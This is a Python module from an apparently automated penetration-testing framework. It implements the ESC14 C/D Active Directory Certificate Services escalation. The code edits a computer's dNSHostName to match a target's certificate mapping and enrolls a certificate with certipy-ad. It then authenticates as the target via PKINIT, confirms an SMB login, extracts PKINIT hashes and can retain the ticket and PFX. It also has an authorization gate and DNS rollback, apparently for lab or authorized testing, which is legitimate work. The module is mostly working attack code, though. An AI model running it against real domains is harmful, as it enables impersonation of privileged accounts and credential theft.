"""ESC14 C/D: existing subject mapping via a reversible computer DNS edit.

The current identity must be the computer whose dNSHostName is writable and
whose enrollment rights already exist. The target mapping, CA and KDC are
never changed. A certificate, target ticket, and exact DNS restore are required.
"""
from __future__ import annotations

import re
import tempfile
from pathlib import Path

from cryptography import x509
from cryptography.hazmat.primitives.serialization.pkcs12 import load_key_and_certificates
from cryptography.x509.oid import ExtendedKeyUsageOID

from .. import netresolve, proof
from ..recommend import ParamSpec, values
from ._reveal_common import pkinit_hashes
from .adcs_esc1 import _RE_AUTH_OK, _RE_CCACHE, _RE_REQ_ISSUED
from .adcs_esc14 import _account, _CACHE_LOGIN, _MAX_PFX_BYTES, _SMARTCARD_LOGON
from .adcs_esc14_email import ADCSESC14EmailExecutor, _SID_EXTENSION, _SID_URL
from .base import StepRecord, redact_argv
from .forge_common import _shred


_SUBJECT = re.compile(r"^CN=([A-Za-z0-9][A-Za-z0-9.-]{0,254})$", re.I)
_ISSUER_SUBJECT = re.compile(r"^X509:<I>([^<>]+)<S>([^<>]+)$", re.I)
_SUBJECT_ONLY = re.compile(r"^X509:<S>([^<>]+)$", re.I)


def _subject_certificate_matches(path: Path, subject: str, issuer: str | None) -> bool:
    if not path.is_file() or path.is_symlink() or not 0 < path.stat().st_size <= _MAX_PFX_BYTES:
        return False
    try:
        key, cert, _ = load_key_and_certificates(path.read_bytes(), None)
        if key is None or cert is None:
            return False
        eku = cert.extensions.get_extension_for_class(x509.ExtendedKeyUsage).value
        if ExtendedKeyUsageOID.CLIENT_AUTH not in eku and _SMARTCARD_LOGON not in eku:
            return False
        # AD altSecurityIdentities uses the forward RDN order, while
        # rfc4514_string() displays the reverse order for full DNs.
        actual_subject = ",".join(rdn.rfc4514_string() for rdn in cert.subject.rdns)
        actual_issuer = ",".join(rdn.rfc4514_string() for rdn in cert.issuer.rdns)
        if actual_subject.casefold() != subject.casefold():
            return False
        if issuer is not None and actual_issuer.casefold() != issuer.casefold():
            return False
        try:
            san = cert.extensions.get_extension_for_class(x509.SubjectAlternativeName).value
            if any(isinstance(value, x509.OtherName) for value in san):
                return False
            if any(isinstance(value, x509.UniformResourceIdentifier)
                   and value.value.casefold().startswith(_SID_URL) for value in san):
                return False
        except x509.ExtensionNotFound:
            pass
        try:
            cert.extensions.get_extension_for_oid(_SID_EXTENSION)
        except x509.ExtensionNotFound:
            return True
        return False
    except (ValueError, TypeError, x509.ExtensionNotFound):
        return False


class _ADCSESC14SubjectExecutor(ADCSESC14EmailExecutor):
    mapping_pattern = _SUBJECT_ONLY
    scenario = "D"
    source_description = "computer DNS"
    credential_error = "computer_credential_required"
    source_unreadable_error = "computer_dns_unreadable"
    source_already_error = "computer_dns_already_matches"
    source_unconfirmed_error = "esc14_subject_dns_unconfirmed"
    source_restore_error = "esc14_subject_dns_restore_unverified"
    source_write_op = "esc14_subject_computer_dns_write"
    source_step_suffix = "dns"
    verified_recipe = True  # owned-lab CLI proof: both variants, default and retained
    recipe_ref = (
        "existing subject target mapping -> temporary computer dNSHostName edit "
        "-> no-SID client-auth certificate -> target PKINIT and ticket login "
        "-> exact computer DNS restore"
    )

    def param_specs(self, ctx, finding):
        e = finding.entity or {}
        return [
            ParamSpec("ca_host", "target_host", "Issuing CA host.",
                      e.get("ca_host") or finding.host or None, "Explicit CA endpoint."),
            ParamSpec("ca", "free", "Issuing CA name.", e.get("ca"), "No implicit CA selector."),
            ParamSpec("template", "free", "No-SID client-auth template whose subject CN uses computer DNS.",
                      e.get("template"), "Issued certificate is checked independently."),
            ParamSpec("target_account", "escalation_target", "Principal with an existing subject mapping.",
                      e.get("target_account"), "Target mapping is read, never changed."),
            ParamSpec("mapping_subject", "free", "Select a mapped CN if several exist.",
                      e.get("mapping_subject") or "", "Otherwise one mapping is required.", required=False),
            ParamSpec("reauth_target", "target_host", "SMB host for target-ticket proof.",
                      e.get("reauth_target") or ctx.config.dc_ip, "Exact cache-backed login."),
        ]

    def steps_preview(self, ctx, finding, params):
        v = values(params)
        return [
            f"read existing {self.scenario} mapping on {v['target_account']} and current computer DNS name",
            "temporarily set current computer dNSHostName to the mapped CN; read back",
            f"certipy-ad req -ca {v['ca']} -template {v['template']} -target {v['ca_host']}",
            "require exact subject and issuer (when mapped), client auth, no SID/UPN",
            f"certipy-ad auth as {v['target_account']}; cache-backed SMB on {v['reauth_target']}",
            "restore exact prior dNSHostName and destroy temporary bearer files",
            ("privately retain proved PFX and ticket" if ctx.config.retain_access
             else "privately hand off target ticket only"),
        ]

    def _read_dns(self, ctx, auth, account, steps, label):
        row = self._read_object(ctx, auth, account,
                                ["sAMAccountName", "objectClass", "dNSHostName"], steps, label)
        if row is None:
            return False, None
        classes = row.get("objectClass") or []
        if not isinstance(classes, list) or "computer" not in [str(x).casefold() for x in classes]:
            return False, None
        dns = row.get("dNSHostName")
        if dns is None or dns == []:
            return True, None
        if isinstance(dns, list) and len(dns) == 1:
            dns = dns[0]
        if isinstance(dns, str) and dns:
            return True, dns
        return False, None

    def _set_dns(self, ctx, auth, account, dns, steps, label):
        argv = [*self._bloody(ctx, auth), "set", "object", account, "dNSHostName"]
        if dns is not None:
            argv += ["-v", dns]
        res = ctx.runner.run(argv, timeout=ctx.config.tool_timeout_s)
        safe = ["<mapped subject>" if i and argv[i - 1] == "-v" else arg
                for i, arg in enumerate(argv)]
        ok = res.returncode == 0 and not res.error and not res.timed_out
        steps.append(StepRecord(label, ok, redact_argv(safe), res.returncode))
        return ok

    def _identity_eligible(self, ctx, auth):
        return auth is not None and auth[0].endswith("$")

    def _read_source(self, ctx, auth, account, steps, label):
        return self._read_dns(ctx, auth, account, steps, label)

    def _set_source(self, ctx, auth, account, value, steps, label, *, expected=None):
        return self._set_dns(ctx, auth, account, value, steps, label)

    def _source_matches(self, current, mapped, baseline=None):
        return isinstance(current, str) and current.casefold() == mapped.casefold()

    def teardown(self, ctx, obligation, steps=None):
        steps = [] if steps is None else steps
        auth = self._auth(ctx)
        folder = Path(obligation["folder"])
        restored = False
        try:
            if auth is not None:
                readable, current = self._read_source(ctx, auth, obligation["victim"], steps,
                                                       "read_esc14_subject_before_restore")
                baseline = obligation["baseline"]
                if readable and current == baseline:
                    restored = True
                elif readable and self._source_matches(current, obligation["dns"], baseline):
                    wrote = self._set_source(ctx, auth, obligation["victim"], baseline,
                                             steps, f"restore_esc14_subject_{self.source_step_suffix}",
                                             expected=current)
                    readable, after = self._read_source(ctx, auth, obligation["victim"], steps,
                                                        f"verify_esc14_subject_{self.source_step_suffix}")
                    restored = wrote and readable and after == baseline
        finally:
            _shred(folder)
        gone = not list(folder.glob("*.pfx")) and not list(folder.glob("*.ccache"))
        return {"performed": True, "verified": restored and gone,
                "method": f"restore exact prior {self.source_description}, read back, destroy PFX/cache"}

    def execute(self, ctx, finding, params):
        cfg, v = ctx.config, values(params)
        steps, errors = [], []
        gate = {"classifier": "not_required", "op": None}
        mutation = {"applied": False,
                    "rollback": {"performed": False, "verified": False, "method": None}}
        artifact = {"_reveal": [], "steps": [], "gate": gate, "mutation": mutation,
                    "terminal_fact": None, "complete": False, "errors": errors}
        ctx._pending_reveal_artifact = artifact

        def finish():
            artifact["steps"] = [step.as_step() for step in steps]
            return artifact

        auth = self._auth(ctx)
        if not self._identity_eligible(ctx, auth):
            errors.append(self.credential_error)
            return finish()
        if cfg.retain_access and ctx.composed:
            errors.append("retention_unsupported_in_composed_chain")
            return finish()
        target = v["target_account"]
        row = self._read_object(ctx, auth, target,
                                ["sAMAccountName", "objectClass", "altSecurityIdentities"],
                                steps, "read_esc14_subject_target_mapping")
        if row is None:
            errors.append("target_mapping_unreadable")
            return finish()
        classes = row.get("objectClass") or []
        if not isinstance(classes, list) or not any(
                str(x).casefold() in {"user", "computer"} for x in classes):
            errors.append("target_not_principal")
            return finish()
        mappings = row.get("altSecurityIdentities") or []
        if not isinstance(mappings, list) or not all(isinstance(x, str) for x in mappings):
            errors.append("target_mapping_invalid")
            return finish()
        candidates = []
        for value in mappings:
            match = self.mapping_pattern.fullmatch(value)
            if match:
                issuer, subject = (match[1], match[2]) if self.scenario == "C" else (None, match[1])
                if _SUBJECT.fullmatch(subject):
                    candidates.append((issuer, subject))
        selected = (v["mapping_subject"] or "").strip()
        if selected:
            candidates = [(issuer, subject) for issuer, subject in candidates
                          if subject.casefold() == selected.casefold()]
        if len(candidates) != 1:
            errors.append("subject_mapping_unavailable_or_ambiguous")
            return finish()
        issuer, subject = candidates[0]
        dns = _SUBJECT.fullmatch(subject)[1]
        victim = auth[0]
        if _account(target).casefold() == _account(victim).casefold():
            errors.append("target_equals_source")
            return finish()
        readable, baseline = self._read_source(ctx, auth, victim, steps,
                                               f"baseline_esc14_subject_{self.source_step_suffix}")
        if not readable:
            errors.append(self.source_unreadable_error)
            return finish()
        if self._source_matches(baseline, dns, baseline):
            errors.append(self.source_already_error)
            return finish()
        op = self.source_write_op
        verdict = ctx.authorizer.authorize(op, {"victim": victim, "target_account": target})
        if verdict == "denied":
            gate.update(classifier="denied", op=op)
            errors.append("gate_denied:" + op)
            return finish()
        if verdict == "approved":
            gate.update(classifier="approved", op=op)

        Path(ctx.output_dir).mkdir(parents=True, exist_ok=True)
        with tempfile.TemporaryDirectory(prefix=".esc14-subject-", dir=ctx.output_dir) as scratch:
            folder = Path(scratch)
            pfx = folder / "enrolled.pfx"
            obligation = {"victim": victim, "baseline": baseline,
                          "dns": dns, "folder": scratch}
            ctx._pending_teardown = obligation
            edited = issued = authenticated = reauthed = False
            pfx_bytes = cache_bytes = None
            try:
                before_ok, before = self._read_source(ctx, auth, victim, steps,
                                                      f"recheck_esc14_subject_{self.source_step_suffix}")
                if not before_ok or before != baseline:
                    errors.append("esc14_subject_baseline_changed")
                else:
                    wrote = self._set_source(ctx, auth, victim, dns, steps,
                                             f"set_esc14_subject_{self.source_step_suffix}",
                                             expected=before)
                    mutation["applied"] = wrote
                    read_ok, current = self._read_source(ctx, auth, victim, steps,
                                                         f"verify_esc14_subject_{self.source_step_suffix}_set")
                    edited = wrote and read_ok and self._source_matches(current, dns, baseline)
                    if not edited:
                        errors.append(self.source_unconfirmed_error)
                if edited:
                    user, certipy_auth, _ = auth
                    req_argv = ["certipy-ad", "req", "-u", f"{user}@{cfg.domain}",
                                *certipy_auth, "-dc-ip", cfg.dc_ip, "-ca", v["ca"],
                                "-template", v["template"], "-target", v["ca_host"],
                                "-out", pfx.name]
                    res = ctx.runner.run(req_argv, timeout=cfg.tool_timeout_s,
                                         cwd=scratch, env={"KRB5CCNAME": None})
                    issued = (res.returncode == 0 and not res.error and not res.timed_out
                              and bool(_RE_REQ_ISSUED.search((res.stdout or "") + (res.stderr or "")))
                              and _subject_certificate_matches(pfx, subject, issuer))
                    steps.append(StepRecord("enroll_esc14_subject_certificate", issued,
                                            redact_argv(req_argv), res.returncode))
                    if not issued:
                        errors.append("esc14_subject_certificate_unavailable")
                if issued:
                    auth_argv = ["certipy-ad", "auth", "-pfx", str(pfx),
                                 "-username", _account(target), "-domain", cfg.domain,
                                 "-dc-ip", cfg.dc_ip]
                    res = ctx.runner.run(auth_argv, timeout=cfg.tool_timeout_s,
                                         cwd=scratch, env={"KRB5CCNAME": None},
                                         input_data="Y\nY\n")
                    output = (res.stdout or "") + (res.stderr or "")
                    match = _RE_CCACHE.search(output)
                    cache = folder / Path(match[1]).name if match else None
                    principal = f"{_account(target)}@{cfg.domain}"
                    authenticated = (res.returncode == 0 and not res.error and not res.timed_out
                                     and bool(_RE_AUTH_OK.search(output)) and cache is not None
                                     and cache.is_file()
                                     and bool(re.search(r"Using principal:\s*['\"]?"
                                                        + re.escape(principal) + r"(?:['\"]|\s|$)",
                                                        output, re.I)))
                    steps.append(StepRecord("pkinit_as_mapped_target", authenticated,
                                            redact_argv(auth_argv), res.returncode))
                    if not authenticated:
                        errors.append("esc14_subject_pkinit_failed")
                if authenticated:
                    access_argv = ["nxc", "smb", v["reauth_target"], "--use-kcache",
                                   *netresolve.nxc_kerberos_flags(cfg)]
                    res = ctx.runner.run(access_argv, timeout=cfg.tool_timeout_s,
                                         cwd=scratch, env={"KRB5CCNAME": str(cache)})
                    identities = [_account(m[1]).casefold()
                                  for m in _CACHE_LOGIN.finditer(res.stdout or "")]
                    reauthed = res.returncode == 0 and _account(target).casefold() in identities
                    steps.append(StepRecord("target_ticket_login", reauthed,
                                            redact_argv(access_argv), res.returncode))
                    if not reauthed:
                        errors.append("esc14_subject_target_login_failed")
                    else:
                        artifact["_reveal"].extend(pkinit_hashes(self.technique, target, output))
                        cache_bytes = cache.read_bytes()
                        if cfg.retain_access:
                            pfx_bytes = pfx.read_bytes()
            finally:
                mutation["rollback"] = self.teardown(ctx, obligation, steps)
                if mutation["rollback"]["verified"]:
                    ctx._pending_teardown = None
                else:
                    errors.append(self.source_restore_error)

            complete = edited and issued and authenticated and reauthed and mutation["rollback"]["verified"]
            if complete and cfg.retain_access:
                try:
                    self._retain_credentials(ctx, target, pfx_bytes, cache_bytes)
                except (ValueError, OSError, TypeError):
                    complete = False
                    errors.append("retention_persistence_failed")
                else:
                    mutation["retained"] = True
            if complete:
                artifact["_ccache_bytes"] = cache_bytes
            artifact["complete"] = complete
            artifact["terminal_fact"] = proof.build_terminal_fact(
                self.terminal_kind, ok=complete, impersonated=f"{_account(target)}@{cfg.domain}",
                predicate=(f"used an existing ESC14-{self.scenario} target mapping, restored {self.source_description}, "
                           "and authenticated as target through a new certificate and ticket"
                           if complete else "ESC14 subject target authentication or rollback not proved"),
                proof_token=proof.proof_token(self.technique, cfg.domain, target, v["ca"],
                                              "mapped_auth" if complete else "unconfirmed"),
                extra={"ca": v["ca"], "template": v["template"],
                       "target_account": target, "ca_host": v["ca_host"]},
            )
        return finish()


class ADCSESC14IssuerSubjectExecutor(_ADCSESC14SubjectExecutor):
    technique = "ADCS-ESC14-C"
    mapping_pattern = _ISSUER_SUBJECT
    scenario = "C"


class ADCSESC14SubjectOnlyExecutor(_ADCSESC14SubjectExecutor):
    technique = "ADCS-ESC14-D"
    mapping_pattern = _SUBJECT_ONLY
    scenario = "D"
